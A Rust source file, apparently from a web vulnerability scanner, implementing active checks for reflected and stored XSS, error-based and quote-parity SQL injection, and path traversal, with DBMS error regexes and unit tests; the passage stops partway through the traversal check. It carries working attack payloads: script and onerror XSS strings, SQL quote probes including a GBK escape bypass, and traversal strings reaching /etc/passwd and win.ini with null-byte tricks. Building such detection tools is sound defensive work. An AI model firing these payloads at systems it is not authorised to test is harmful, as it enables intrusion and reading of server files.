//! Active check corpus: probes driven per insertion point.

use crate::reflection::{breakout_probe, confirm_execution, find_reflections, ReflectContext};
use vane_core::active::{ActiveCheck, ActiveCheckContext};
use vane_core::http::Request;
use vane_core::issue::{Confidence, Finding, Severity};
use vane_core::task::CheckScope;
use vane_core::{InsertionKind, InsertionPoint, Phase};

pub fn all_active_checks() -> Vec<Box<dyn ActiveCheck>> {
    let mut checks: Vec<Box<dyn ActiveCheck>> = vec![
        Box::new(ReflectedXss),
        Box::new(SqlInjectionError),
        Box::new(FilePathTraversal),
        Box::new(OpenRedirect),
        Box::new(JwtNoneAlg),
        Box::new(StoredXss),
    ];
    checks.extend(crate::injection::injection_checks());
    checks.extend(crate::blind_checks::all_blind_checks());
    checks.extend(crate::smuggling::smuggling_checks());
    checks.extend(crate::active_extra::extra_active_checks());
    checks.extend(crate::active_more::more_active_checks());
    checks.extend(crate::active_logic::logic_checks());
    checks
}

/// Unique per-probe canary so evidence is attributable.
fn marker(check: &str, nonce: u32) -> String {
    format!("vane{check}{nonce:04x}")
}

/// Build a probe with the payload encoded for the insertion point's syntax
/// (see [`crate::helpers::encode_splice`]).
fn probe_request(ip: &InsertionPoint, base: &Request, payload: &[u8]) -> Request {
    let mut encoded = Vec::new();
    if takes_raw_bytes(ip) {
        for chunk in payload.utf8_chunks() {
            encoded.extend(crate::helpers::encode_splice(ip, chunk.valid()));
            for byte in chunk.invalid() {
                encoded.extend(format!("%{byte:02X}").into_bytes());
            }
        }
    } else {
        encoded = crate::helpers::encode_splice(ip, &String::from_utf8_lossy(payload));
    }
    ip.build_request(base, &encoded)
}

/// Whether bytes that are not text can be sent here, percent-encoded.
fn takes_raw_bytes(ip: &InsertionPoint) -> bool {
    matches!(
        ip.kind,
        vane_core::InsertionKind::ParamUrl | vane_core::InsertionKind::ParamBody
    )
}

// ------------------------------------------------------------- reflected XSS

struct ReflectedXss;
impl ActiveCheck for ReflectedXss {
    fn id(&self) -> &'static str {
        "xss.reflected"
    }
    fn phase(&self) -> Phase {
        Phase::A2
    }
    fn scope(&self) -> CheckScope {
        CheckScope::InsertionPoint
    }
    fn issue_def_id(&self) -> u32 {
        2097920
    }

    fn run<'a>(
        &'a self,
        ctx: &'a ActiveCheckContext<'a>,
    ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Vec<Finding>> + Send + 'a>> {
        Box::pin(async move {
            let Some(ip) = ctx.insertion_point else {
                return vec![];
            };
            if ctx.exchange.response.is_none() {
                return vec![];
            }
            let base = &ctx.exchange.request;
            // Process-unique canary: two insertion points (or two pages) never
            // share one, so a reflection is attributable to this probe only.
            let nonce = XSS_CANARY_NONCE.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
            let canary = marker("Xss", nonce);

            // Step 1: plain canary → find reflection contexts.
            let probe = probe_request(ip, base, canary.as_bytes());
            let Ok(resp) = ctx.http.send(probe.clone()).await else {
                return vec![];
            };
            // Validation may refuse plain text ("must contain a tag") while
            // letting markup through.
            let refused = matches!(resp.status(), 400 | 403 | 406 | 422)
                && matches!(
                    ip.kind,
                    vane_core::InsertionKind::ParamUrl | vane_core::InsertionKind::ParamBody
                );
            if !renders_as_html(&resp) && !refused {
                // JSON/plain-text responses do not execute markup in a
                // browser; reflection there is not reflected XSS.
                return vec![];
            }
            let mut contexts: Vec<ReflectContext> = Vec::new();
            for (_, c) in find_reflections(resp.body(), canary.as_bytes()) {
                if !contexts.contains(&c) {
                    contexts.push(c);
                }
            }
            let mut attempts: Vec<(ReflectContext, Vec<u8>)> = Vec::new();
            for context in contexts {
                attempts.extend(
                    breakout_probe(context, &canary)
                        .into_iter()
                        .map(|p| (context, p)),
                );
            }
            if attempts.is_empty() && refused {
                attempts.extend(
                    crate::reflection::markup_probes(&canary)
                        .into_iter()
                        .map(|p| (ReflectContext::HtmlText, p)),
                );
            }

            // Step 2: breakout probes for each observed context. A finding
            // requires the HTML5 parse of the response to contain the canary
            // as live code (see `confirm_execution`).
            {
                for (context, payload) in attempts {
                    let probe = probe_request(ip, base, &payload);
                    let Ok(resp) = ctx.http.send(probe.clone()).await else {
                        continue;
                    };
                    if !renders_as_html(&resp) {
                        continue;
                    }
                    let Some(sink) = confirm_execution(resp.body(), &canary) else {
                        continue;
                    };
                    let explicit_html = resp
                        .header("content-type")
                        .is_some_and(|c| c.to_ascii_lowercase().contains("html"));
                    let mut f = ctx.finding(
                        self.issue_def_id(),
                        format!(
                            "Parameter '{}' reflects into {} context; the payload {} broke out and the parsed response contains the canary {canary} as executable code in {}.",
                            ip.name,
                            context_name(context),
                            String::from_utf8_lossy(&payload),
                            sink.describe()
                        ),
                        if explicit_html {
                            Confidence::Certain
                        } else {
                            Confidence::Firm
                        },
                    );
                    f.severity = Severity::High;
                    f.evidence = vec![
                        ctx.exchange.clone(),
                        vane_core::http::HttpExchange::observed(probe, resp),
                    ];
                    return vec![f]; // one confirmed finding per parameter
                }
            }
            // No execution: reflection alone is not reported.
            vec![]
        })
    }
}

static XSS_CANARY_NONCE: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(1);

/// A browser renders the response as HTML: explicit `text/html` /
/// `application/xhtml+xml`, or no Content-Type at all (content sniffing).
pub fn renders_as_html(resp: &vane_core::http::Response) -> bool {
    match resp.header("content-type") {
        None => true,
        Some(ct) => {
            let ct = ct.to_ascii_lowercase();
            ct.contains("html") || ct.trim().is_empty()
        }
    }
}

fn context_name(c: ReflectContext) -> &'static str {
    match c {
        ReflectContext::HtmlText => "HTML text",
        ReflectContext::RawText(_) => "raw element text",
        ReflectContext::InsideTag => "tag structure",
        ReflectContext::AttrDouble => "double-quoted attribute",
        ReflectContext::AttrSingle => "single-quoted attribute",
        ReflectContext::AttrUnquoted => "unquoted attribute",
        ReflectContext::Comment => "HTML comment",
        ReflectContext::ScriptString => "script string",
        ReflectContext::ScriptCode => "script code",
        ReflectContext::Style => "style",
    }
}

// --------------------------------------------------------------- stored XSS
// First-order checks can only see their own response. A stored bug persists
// the payload and renders it later, so this check does not decide anything:
// it injects marker-bearing payloads and registers them. The runner's revisit
// pass re-fetches every page and reports a hit in an executable position.

/// Process-wide marker counter: guarantees unique tokens even when different
/// pages put the same parameter at the same byte offset.
static STORED_MARKER_NONCE: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(1);

struct StoredXss;
impl ActiveCheck for StoredXss {
    fn id(&self) -> &'static str {
        "xss.stored"
    }
    fn phase(&self) -> Phase {
        Phase::S2
    }
    fn scope(&self) -> CheckScope {
        CheckScope::Request
    }
    fn issue_def_id(&self) -> u32 {
        2097936
    }

    fn run<'a>(
        &'a self,
        ctx: &'a ActiveCheckContext<'a>,
    ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Vec<Finding>> + Send + 'a>> {
        Box::pin(async move {
            let Some(registry) = ctx.stored else {
                return vec![];
            };
            let base = &ctx.exchange.request;
            let mut findings = Vec::new();
            // A form that changes one record overwrites its values each time,
            // also when other checks send it. What it saved is looked for at
            // once; the final pass would come too late.
            let changes_record = base.parsed().method != "GET" || base.query_pairs().len() > 1;
            let near = match changes_record {
                true => registry.near(&base.url),
                false => Vec::new(),
            };

            for ip in ctx.insertion_points {
                // Only positions that a server plausibly persists and later
                // renders. Headers, cookies, and the raw path are not storage.
                if !matches!(
                    ip.kind,
                    InsertionKind::ParamUrl
                        | InsertionKind::ParamBody
                        | InsertionKind::ParamJson
                        | InsertionKind::ParamXml
                        | InsertionKind::ParamXmlAttribute
                        | InsertionKind::ParamMultipart
                ) {
                    continue;
                }
                // Three payload shapes with distinct markers so each hit is
                // attributable to the syntax that survived storage.
                let variants: [(&str, &str); 3] = [
                    ("script", "<script>{m}()</script>"),
                    ("breakout", "\"><script>{m}()</script>"),
                    ("img", "<img src=x onerror={m}()>"),
                ];
                for (vi, (name, template)) in variants.iter().enumerate() {
                    // A process-wide counter keeps markers unique even when two
                    // pages place the parameter at the same byte offset.
                    let nonce =
                        STORED_MARKER_NONCE.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                    // The end is marked, or number 35 would be found inside 352.
                    let marker = format!("vaneStored{nonce:x}v{vi}z");
                    let payload = template.replace("{m}", &marker);
                    let request =
                        ip.build_request(base, &crate::helpers::encode_splice(ip, &payload));
                    let Ok(resp) = ctx.http.send(request.clone()).await else {
                        continue;
                    };
                    let reflected_at_injection =
                        String::from_utf8_lossy(resp.body()).contains(marker.as_str());
                    registry.register(vane_core::stored::StoredProbe {
                        marker: marker.clone(),
                        issue_def_id: self.issue_def_id(),
                        injection_url: base.url.as_str().to_string(),
                        parameter: ip.name.clone(),
                        detail: format!(
                            "The stored payload injected into parameter '{}' (kind {}, variant '{}') appeared on a later page in an executable position.",
                            ip.name,
                            ip.kind.as_str(),
                            name
                        ),
                        reflected_at_injection,
                        injection: vane_core::http::HttpExchange::observed(
                            request.clone(),
                            resp.clone(),
                        ),
                    });
                    if vi + 1 < variants.len() {
                        continue;
                    }
                    for page in &near {
                        let get = Request::get(page.clone());
                        let Ok(shown) = ctx.http.send(get.clone()).await else {
                            continue;
                        };
                        if !renders_as_html(&shown)
                            || !crate::reflection::detonates(shown.body(), marker.as_bytes())
                        {
                            continue;
                        }
                        let mut f = ctx.finding(
                            self.issue_def_id(),
                            format!(
                                "The value of parameter '{}' is stored, and {page} shows it as part of the page's code. Marker '{marker}' was found there in an executable position right after it was submitted.",
                                ip.name
                            ),
                            Confidence::Certain,
                        );
                        f.parameter = Some(ip.name.clone());
                        f.evidence = vec![
                            vane_core::http::HttpExchange::observed(request, resp),
                            vane_core::http::HttpExchange::observed(get, shown),
                        ];
                        findings.push(f);
                        break;
                    }
                }
            }
            findings
        })
    }
}

// ---------------------------------------------------------- SQLi (error-based)

/// DBMS error signatures (case-insensitive regexes). Each is specific to a
/// database engine or driver: generic words such as "odbc", "jdbc", or a bare
/// "ORA-" are deliberately absent because ordinary pages contain them.
const SQL_ERROR_PATTERNS: &[(&str, &str)] = &[
    // Only errors about the statement itself. A value that cannot be converted
    // ("invalid input syntax for type integer: \"1'\"") reached the database
    // as data, which is the opposite of an injection.
    // MySQL / MariaDB
    (r"you have an error in your sql syntax", "MySQL"),
    (
        r"check the manual that (corresponds|fits) to your (mysql|mariadb) server version",
        "MySQL",
    ),
    (r"warning.{0,40}\bmysqli?_\w+\(", "MySQL"),
    (r"mysqlsyntaxerrorexception", "MySQL"),
    (r"valid mysql result", "MySQL"),
    (
        r"unknown column '[^']{1,64}' in '(field list|where clause)'",
        "MySQL",
    ),
    (r"com\.mysql\.(cj\.)?jdbc", "MySQL"),
    (r"mysqlclient\.mysqlexception", "MySQL"),
    (r"sqlstate\[(42000|42s22|hy000)\]", "MySQL/PDO"),
    // PostgreSQL
    (r"postgresql.{0,40}error", "PostgreSQL"),
    (r"warning.{0,40}\bpg_\w+\(", "PostgreSQL"),
    (r"valid postgresql result", "PostgreSQL"),
    (r"npgsql\.(npgsql|postgres)exception", "PostgreSQL"),
    (r"pg::(syntaxerror|undefinedcolumn)", "PostgreSQL"),
    (r"org\.postgresql\.util\.psqlexception", "PostgreSQL"),
    (r#"syntax error at or near ["\\]"#, "PostgreSQL"),
    (
        r"unterminated quoted (string|identifier) at or near",
        "PostgreSQL",
    ),
    // Microsoft SQL Server
    (
        r"unclosed quotation mark after the character string",
        "Microsoft SQL Server",
    ),
    (r"incorrect syntax near\b", "Microsoft SQL Server"),
    (
        r"system\.data\.sqlclient\.sqlexception",
        "Microsoft SQL Server",
    ),
    (
        r"microsoft\.data\.sqlclient\.sqlexception",
        "Microsoft SQL Server",
    ),
    (
        r"\[microsoft\]\[odbc sql server driver\]",
        "Microsoft SQL Server",
    ),
    (r"\[sql server\]", "Microsoft SQL Server"),
    (
        r"warning.{0,40}\b(mssql|sqlsrv)_\w+\(",
        "Microsoft SQL Server",
    ),
    (r"com\.microsoft\.sqlserver\.jdbc", "Microsoft SQL Server"),
    // Oracle
    (
        r"\bora-(00933|00921|00936|01756|00907|00904|00942|06512)\b",
        "Oracle",
    ),
    (r"quoted string not properly terminated", "Oracle"),
    (r"sql command not properly ended", "Oracle"),
    (r"oracle\.jdbc\.(driver|oracledriver)", "Oracle"),
    (r"warning.{0,40}\b(oci|ora)_\w+\(", "Oracle"),
    // SQLite
    (r"sqlite3?\.operationalerror", "SQLite"),
    (r"system\.data\.sqlite\.sqliteexception", "SQLite"),
    (r"sqlite3::sqlexception", "SQLite"),
    (r"\bsqlite_error\b(\]|: )", "SQLite"),
    (r"sqlite error \d+:", "SQLite"),
    (r"unrecognized token: \x22", "SQLite"),
    (r#"near "[^"]{0,40}": syntax error"#, "SQLite"),
    (r"org\.sqlite\.sqliteexception", "SQLite"),
    // IBM DB2
    (r"db2 sql error", "IBM DB2"),
    (r"cli driver.{0,40}db2", "IBM DB2"),
    (r"com\.ibm\.db2\.jcc", "IBM DB2"),
    // Java databases
    (r"syntax error in sql statement \x22", "H2"),
    (r"unexpected token: .{1,80} in statement \[", "HSQLDB"),
    (r"syntax error: encountered \x22", "Derby"),
    // Generic driver layers that only appear in database exceptions
    (r"\bbad sql grammar \[", "JDBC"),
    (r"java\.sql\.sqlsyntaxerrorexception", "JDBC"),
    (
        r"microsoft ole db provider for (odbc drivers|sql server)",
        "OLE DB",
    ),
    (r"\[odbc [^\]]{1,40} driver\]", "ODBC"),
    (r"pdoexception: sqlstate", "PDO"),
    (r"sequelizedatabaseerror", "Sequelize"),
    (r"hibernate\.exception\.sqlgrammarexception", "Hibernate"),
];

fn sql_error_regexes() -> &'static [(regex::Regex, &'static str)] {
    static RE: std::sync::OnceLock<Vec<(regex::Regex, &'static str)>> = std::sync::OnceLock::new();
    RE.get_or_init(|| {
        SQL_ERROR_PATTERNS
            .iter()
            .map(|(p, dbms)| {
                (
                    regex::RegexBuilder::new(p)
                        .case_insensitive(true)
                        .build()
                        .expect("static SQL error pattern compiles"),
                    *dbms,
                )
            })
            .collect()
    })
}

/// Undo the quoting an error message gets when an error page (HTML) or an
/// API (JSON) embeds it, so `near &quot;x&quot;` reads `near "x"`.
fn unescape_message(text: &str) -> String {
    if !text.contains('&') && !text.contains('\\') {
        return text.to_string();
    }
    [
        ("&quot;", "\""),
        ("&#34;", "\""),
        ("&#39;", "'"),
        ("&#x27;", "'"),
        ("&apos;", "'"),
        ("&lt;", "<"),
        ("&gt;", ">"),
        ("&amp;", "&"),
        ("\\\"", "\""),
    ]
    .iter()
    .fold(text.to_string(), |t, (from, to)| t.replace(from, to))
}

/// First DBMS error signature in `body` that is not already present in
/// `baseline` (signatures on the unmodified page prove nothing).
pub fn sql_error_signature(body: &[u8], baseline: &[u8]) -> Option<(String, &'static str)> {
    let text = unescape_message(&String::from_utf8_lossy(body));
    let base = unescape_message(&String::from_utf8_lossy(baseline));
    for (re, dbms) in sql_error_regexes() {
        if let Some(m) = re.find(&text) {
            if !re.is_match(&base) {
                return Some((m.as_str().to_string(), dbms));
            }
        }
    }
    None
}

/// `bytes` for a report: text as it is, other bytes as `\xNN`.
fn printable(bytes: &[u8]) -> String {
    let mut out = String::new();
    for chunk in bytes.utf8_chunks() {
        out.push_str(chunk.valid());
        for byte in chunk.invalid() {
            out.push_str(&format!("\\x{byte:02x}"));
        }
    }
    out
}

/// Error-inducing payloads and their syntax-balanced controls. When the
/// balanced control (`''`, `""`) no longer produces the signature, the quote
/// is provably interpreted by a SQL parser.
const SQL_ERROR_PROBES: &[(&[u8], Option<&[u8]>)] = &[
    (b"'", Some(b"''")),
    (b"\"", Some(b"\"\"")),
    (b"\\", Some(b"\\\\")),
    (b"')", Some(b"'')")),
    (b"'\"(", None),
    (b"`", Some(b"``")),
    SWALLOWS_BACKSLASH,
];

/// Where quotes are escaped with a backslash, and the database reads a
/// character set such as GBK, this byte and the backslash become one
/// character, and the quote is free again. The byte alone is harmless.
const SWALLOWS_BACKSLASH: (&[u8], Option<&[u8]>) = (b"\xdf'", Some(b"\xdf"));

/// What a quote that breaks the statement looks like from outside.
#[derive(Clone, Copy, PartialEq)]
enum Broken {
    /// A server error.
    Status,
    /// A normal answer with other content, such as "internal error".
    Page,
}

/// Whether 1 and 3 quotes break the request the same way while 0, 2 and 4 do
/// not. Returns the status of the broken answer and the exchanges for 1 and 2
/// quotes.
async fn alternates_with_quotes(
    http: &dyn vane_core::active::AuditHttp,
    base: &Request,
    ip: &InsertionPoint,
    orig: &str,
    quote: &str,
    kind: Broken,
) -> Option<(u16, Vec<vane_core::http::HttpExchange>)> {
    use crate::diff::{encoding_residue, Baseline, Fingerprint};
    let mut normal = Vec::new();
    for _ in 0..if kind == Broken::Page { 2 } else { 1 } {
        let resp = http.send(base.clone()).await.ok()?;
        if resp.status() >= 500 {
            return None;
        }
        normal.push(Fingerprint::of(&resp));
    }
    let normal = Baseline::from_samples(&normal)?;
    let ignore = normal.ignore_with(&encoding_residue());
    let mut evidence = Vec::new();
    let mut broken: Option<(u16, Baseline)> = None;
    // The most telling count first: most endpoints that fail on one quote
    // fail on two as well.
    for count in [2, 1, 3, 4] {
        let payload = format!("{orig}{}", quote.repeat(count));
        let probe = probe_request(ip, base, payload.as_bytes());
        let resp = http.send(probe.clone()).await.ok()?;
        let page = Fingerprint::of(&resp);
        let odd = count % 2 == 1;
        let expected = match kind {
            Broken::Status if odd => {
                resp.status() >= 500 && broken.as_ref().is_none_or(|(s, _)| *s == resp.status())
            }
            Broken::Status => resp.status() < 500,
            Broken::Page if odd => {
                normal.different(&page, &ignore)
                    && broken
                        .as_ref()
                        .is_none_or(|(_, first)| first.equivalent(&page, &ignore))
            }
            Broken::Page => normal.equivalent(&page, &ignore),
        };
        if !expected {
            return None;
        }
        if odd && broken.is_none() {
            broken = Some((resp.status(), Baseline::from_samples(&[page])?));
        }
        if count <= 2 {
            evidence.push(vane_core::http::HttpExchange::observed(probe, resp));
        }
    }
    let (status, broken) = broken?;
    // Pages that print the value back show this word, or its encoded form.
    let mut ignore = ignore;
    ignore.extend(["vane", "24vane", "x24vane", "u0024vane", "36"].map(String::from));
    // A command line pairs its quotes as well. Inside an SQL string a bracket is
    // data, but it breaks a command that holds the value without quotes. The
    // other way round, `'x'$vane''` is no SQL, while a shell reads it as `x`,
    // because the variable does not exist.
    for (payload, breaks_sql) in [
        (format!("{orig})"), false),
        (format!("{orig}{quote}$vane{quote}"), true),
    ] {
        let probe = probe_request(ip, base, payload.as_bytes());
        let resp = http.send(probe).await.ok()?;
        let is_broken = match kind {
            Broken::Status => resp.status() == status,
            Broken::Page => broken.equivalent(&Fingerprint::of(&resp), &ignore),
        };
        if is_broken != breaks_sql {
            return None;
        }
    }
    evidence.reverse(); // one quote, then two
    Some((status, evidence))
}

/// Applications often hide the database error behind a generic 500 page. What
/// remains visible is quoting: an odd number of quotes breaks the statement,
/// an even number is an escaped quote and works again. Input validation or a
/// crash on "any quote" does not alternate like that.
async fn quote_parity(
    ctx: &ActiveCheckContext<'_>,
    base: &Request,
    ip: &InsertionPoint,
    orig: &str,
    quote: &str,
    kind: Broken,
    issue_def_id: u32,
) -> Vec<Finding> {
    // Pausing all other traffic holds up the whole scan. Plenty of endpoints
    // fail on any odd input, so the pattern has to show up without it first.
    if alternates_with_quotes(ctx.http, base, ip, orig, quote, kind)
        .await
        .is_none()
    {
        return vec![];
    }
    let quiet = ctx.http.quiet().await;
    let Some((broken_status, exchanges)) =
        alternates_with_quotes(quiet.as_ref(), base, ip, orig, quote, kind).await
    else {
        return vec![];
    };
    drop(quiet);
    let mut evidence = vec![ctx.exchange.clone()];
    evidence.extend(exchanges);
    let mut f = ctx.finding(
        issue_def_id,
        format!(
            "Parameter '{}' reaches a query parser: 1 and 3 appended {quote} characters each {}, while 2 and 4, which SQL reads as escaped quotes, were processed normally. The response hides the database error itself. Measured with no other scan traffic running.",
            ip.name,
            match kind {
                Broken::Status => format!("caused a server error ({broken_status})"),
                Broken::Page => "led to the same page, different from the normal one".to_string(),
            }
        ),
        Confidence::Firm,
    );
    f.severity = Severity::High;
    f.evidence = evidence;
    vec![f]
}

/// Sent where the original value makes the application fail.
const NEUTRAL_VALUE: &str = "vane";

struct SqlInjectionError;
impl ActiveCheck for SqlInjectionError {
    fn id(&self) -> &'static str {
        "sqli.error"
    }
    fn phase(&self) -> Phase {
        Phase::A2
    }
    fn scope(&self) -> CheckScope {
        CheckScope::InsertionPoint
    }
    fn issue_def_id(&self) -> u32 {
        1049088
    }

    fn run<'a>(
        &'a self,
        ctx: &'a ActiveCheckContext<'a>,
    ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Vec<Finding>> + Send + 'a>> {
        Box::pin(async move {
            let Some(ip) = ctx.insertion_point else {
                return vec![];
            };
            let mut base = ctx.exchange.request.clone();
            let mut orig = ip.original_text().trim_matches('"').to_string();
            // Fresh baseline so signatures already on the page are excluded.
            let mut fresh = ctx.http.send(base.clone()).await.ok();
            if fresh.as_ref().is_some_and(|r| r.status() >= 500) {
                // Fails with its own value (a password that is right, a record
                // that is broken). Another value may still be processed.
                let other = probe_request(ip, &base, NEUTRAL_VALUE.as_bytes());
                let answer = ctx.http.send(other.clone()).await.ok();
                if answer.as_ref().is_some_and(|r| r.status() < 500) {
                    (base, orig, fresh) = (other, NEUTRAL_VALUE.to_string(), answer);
                }
            }
            let base = &base;
            let normal = fresh.as_ref().or(ctx.exchange.response.as_ref());
            let baseline = normal.map(|r| r.body().to_vec()).unwrap_or_default();
            let base_status = normal.map(|r| r.status());

            for (suffix, control) in SQL_ERROR_PROBES {
                if suffix.starts_with(SWALLOWS_BACKSLASH.0) && !takes_raw_bytes(ip) {
                    continue;
                }
                let bytes = [orig.as_bytes(), suffix].concat();
                let probe = probe_request(ip, base, &bytes);
                let payload = printable(&bytes);
                let Ok(resp) = ctx.http.send(probe.clone()).await else {
                    continue;
                };
                let Some((sig, backend)) = sql_error_signature(resp.body(), &baseline) else {
                    let broke = resp.status() >= 500 && base_status.is_some_and(|s| s < 500);
                    // Or the page says so in the application's own words.
                    let differs = normal.is_some_and(|n| {
                        use crate::diff::{encoding_residue, Baseline, Fingerprint};
                        n.status() == resp.status()
                            && Baseline::from_samples(&[Fingerprint::of(n)]).is_some_and(|b| {
                                b.different(&Fingerprint::of(&resp), &encoding_residue())
                            })
                    });
                    if (broke || differs) && matches!(*suffix, b"'" | b"\"") {
                        let kind = if broke { Broken::Status } else { Broken::Page };
                        let suffix = if *suffix == b"'" { "'" } else { "\"" };
                        let found =
                            quote_parity(ctx, base, ip, &orig, suffix, kind, self.issue_def_id())
                                .await;
                        if !found.is_empty() {
                            return found;
                        }
                    }
                    continue;
                };
                // Database errors also come from the application's own state
                // (a table being rebuilt, a lock held by another request).
                // With all other traffic paused, the payload must cause the
                // error again while the unmodified request stays clean.
                let clean = |r: &vane_core::http::Response| {
                    sql_error_signature(r.body(), &baseline).is_none()
                };
                // Not worth pausing for unless it repeats as things are.
                if !ctx.http.send(probe.clone()).await.is_ok_and(|r| !clean(&r)) {
                    continue;
                }
                let quiet = ctx.http.quiet().await;
                let before = quiet.send(base.clone()).await;
                let again = quiet.send(probe.clone()).await;
                let after = quiet.send(base.clone()).await;
                let reproduced = before.is_ok_and(|r| clean(&r))
                    && again.is_ok_and(|r| !clean(&r))
                    && after.is_ok_and(|r| clean(&r));
                if !reproduced {
                    continue;
                }
                // Balanced-syntax control.
                let mut confidence = Confidence::Firm;
                let mut evidence = vec![
                    ctx.exchange.clone(),
                    vane_core::http::HttpExchange::observed(probe, resp),
                ];
                let mut control_note = String::new();
                if let Some(control) = control {
                    let bytes = [orig.as_bytes(), control].concat();
                    let creq = probe_request(ip, base, &bytes);
                    let cpayload = printable(&bytes);
                    if let Ok(cresp) = quiet.send(creq.clone()).await {
                        if sql_error_signature(cresp.body(), &baseline).is_none() {
                            confidence = Confidence::Certain;
                            control_note = format!(
                                " The syntax-balanced control '{cpayload}' did not produce the error, so the input is parsed as SQL."
                            );
                        } else if *suffix == SWALLOWS_BACKSLASH.0 {
                            // The database minds the byte, not the quote.
                            continue;
                        } else {
                            control_note = format!(
                                " The syntax-balanced control '{cpayload}' also produced an error."
                            );
                        }
                        evidence.push(vane_core::http::HttpExchange::observed(creq, cresp));
                    }
                }
                let mut f = ctx.finding(
                    self.issue_def_id(),
                    format!(
                        "Parameter '{}' produced a {backend} error (\"{sig}\") when the value '{payload}' was submitted; the error is absent from the unmodified response and was reproduced with no other scan traffic running.{control_note}",
                        ip.name
                    ),
                    confidence,
                );
                f.severity = Severity::High;
                f.evidence = evidence;
                return vec![f];
            }
            vec![]
        })
    }
}

#[cfg(test)]
mod sql_error_tests {
    use super::sql_error_signature;

    #[test]
    fn a_raw_byte_is_sent_percent_encoded() {
        use vane_core::http::Request;
        let base = Request::get("http://t.test/?id=1".parse().unwrap());
        let ips = vane_core::derive_insertion_points(&base, &Default::default());
        let ip = ips
            .iter()
            .find(|ip| ip.kind == vane_core::InsertionKind::ParamUrl)
            .unwrap();
        let probe = super::probe_request(ip, &base, b"1\xdf'");
        let target = &probe.parsed().target;
        assert!(
            ["/?id=1%DF'", "/?id=1%DF%27"].contains(&target.as_str()),
            "{target}"
        );
        assert_eq!(super::printable(b"1\xdf'"), "1\\xdf'");
    }

    #[test]
    fn generic_words_do_not_match() {
        for page in [
            "Download our ODBC and JDBC drivers",
            "Microsoft SQL Server hosting plans",
            "explora-tion of the diaspora-",
            "sqlite_version() docs",
        ] {
            assert!(
                sql_error_signature(page.as_bytes(), b"").is_none(),
                "{page}"
            );
        }
    }

    #[test]
    fn errors_embedded_in_html_and_json_are_recognised() {
        for page in [
            "<title>Error: SQLITE_ERROR: near &quot;&#39;%&#39;&quot;: syntax error</title>",
            r#"{"error":"near \"x\": syntax error"}"#,
        ] {
            assert_eq!(
                sql_error_signature(page.as_bytes(), b"").unwrap().1,
                "SQLite"
            );
        }
    }

    #[test]
    fn java_databases_are_recognised() {
        for (page, name) in [
            (
                r#"{"content":"Syntax error in SQL statement \"SELECT 1 '[*]x'\""}"#,
                "H2",
            ),
            ("Unexpected token: X in statement [SELECT 1 X]", "HSQLDB"),
            (
                r#"Syntax error: Encountered "x" at line 1, column 9."#,
                "Derby",
            ),
            ("StatementCallback; bad SQL grammar [SELECT 'x'']", "JDBC"),
        ] {
            assert_eq!(sql_error_signature(page.as_bytes(), b"").unwrap().1, name);
        }
        // The database refused the value, not the statement.
        let refused = br#"Data conversion error converting "1'"; SQL statement: SELECT 1"#;
        assert!(sql_error_signature(refused, b"").is_none());
    }

    #[test]
    fn real_errors_match_and_baseline_suppresses() {
        let e = b"You have an error in your SQL syntax; check the manual";
        assert_eq!(sql_error_signature(e, b"").unwrap().1, "MySQL");
        assert!(sql_error_signature(e, e).is_none());
        assert_eq!(
            sql_error_signature(b"ORA-01756: quoted string not properly terminated", b"")
                .unwrap()
                .1,
            "Oracle"
        );
        assert_eq!(
            sql_error_signature(
                b"Unclosed quotation mark after the character string ''.",
                b""
            )
            .unwrap()
            .1,
            "Microsoft SQL Server"
        );
    }
}

// ------------------------------------------------------------ path traversal

struct FilePathTraversal;
impl ActiveCheck for FilePathTraversal {
    fn id(&self) -> &'static str {
        "traversal.file"
    }
    fn phase(&self) -> Phase {
        Phase::A2
    }
    fn scope(&self) -> CheckScope {
        CheckScope::InsertionPoint
    }
    fn issue_def_id(&self) -> u32 {
        1049344
    }

    fn run<'a>(
        &'a self,
        ctx: &'a ActiveCheckContext<'a>,
    ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Vec<Finding>> + Send + 'a>> {
        Box::pin(async move {
            let Some(ip) = ctx.insertion_point else {
                return vec![];
            };
            let base = &ctx.exchange.request;
            let mut findings = Vec::new();

            // Baseline: a file signature already on the page proves nothing.
            let baseline = ctx
                .exchange
                .response
                .as_ref()
                .map(|r| String::from_utf8_lossy(r.body()).into_owned())
                .unwrap_or_default();
            let orig = ip.original_text().trim_matches('"').to_string();
            // Preserve a required extension suffix (e.g. `?file=report.pdf`
            // where the app appends/validates `.pdf`) via a null byte.
            let ext = orig
                .rsplit_once('.')
                .map(|(_, e)| e)
                .filter(|e| {
                    !e.is_empty() && e.len() <= 5 && e.bytes().all(|b| b.is_ascii_alphanumeric())
                })
                .map(str::to_string);

            // Full payload set for parameters that look like file references;
            // the two most effective payloads for everything else.
            let filey = looks_like_file_param(&ip.name, &orig);
            let mut payloads: Vec<String> = TRAVERSAL_PAYLOADS
                .iter()
                .take(if filey { TRAVERSAL_PAYLOADS.len() } else { 2 })
                .map(|p| p.to_string())
                .collect();
            if ext.is_some() && filey {
                // The whole original name: some filters look for an allowed
                // file name, others only for its extension.
                let name = orig.rsplit(['/', '\\']).next().unwrap_or(&orig);
                payloads.push(format!("../../../../../../../../etc/passwd%00{name}"));
                payloads.push(format!("{}etc/passwd%00{name}", "%2e%2e/".repeat(8)));
                payloads.push(format!("..\\..\\..\\..\\..\\..\\windows\\win.ini%00{name}"));
            }
            // Filters that insist on the expected directory.
            if let Some((dir, _)) = orig.rsplit_once('/').filter(|_| filey) {
                if !dir.is_empty() && !dir.contains("://") {
                    payloads.push(format!("{dir}/{}etc/passwd", "../".repeat(10)));
                }
            }
            for payload in payloads {
                let probe = probe_request(ip, base, payload.as_bytes());
                let Ok(resp) = ctx.http.send(probe.clone()).await else {
                    continue;
                };
                let body = String::from_utf8_lossy(resp.body());
                let Some(file) = traversal_signature(&body, &baseline) else {
                    continue;
                };
                let mut f = ctx.finding(
                    self.issue_def_id(),
                    format!("Parameter '{}' with file path payload '{payload}' returned the contents of {file}.", ip.name),
                    Confidence::Certain,
                );
                f.severity = Severity::High;
                f.evidence = vec![
                    ctx.exchange.clone(),
                    vane_core::http::HttpExchange::observed(probe, resp),
                ];
                findings.push(f);
                break;
            }
            if findings.is_empty() && filey && ext.is_some() {
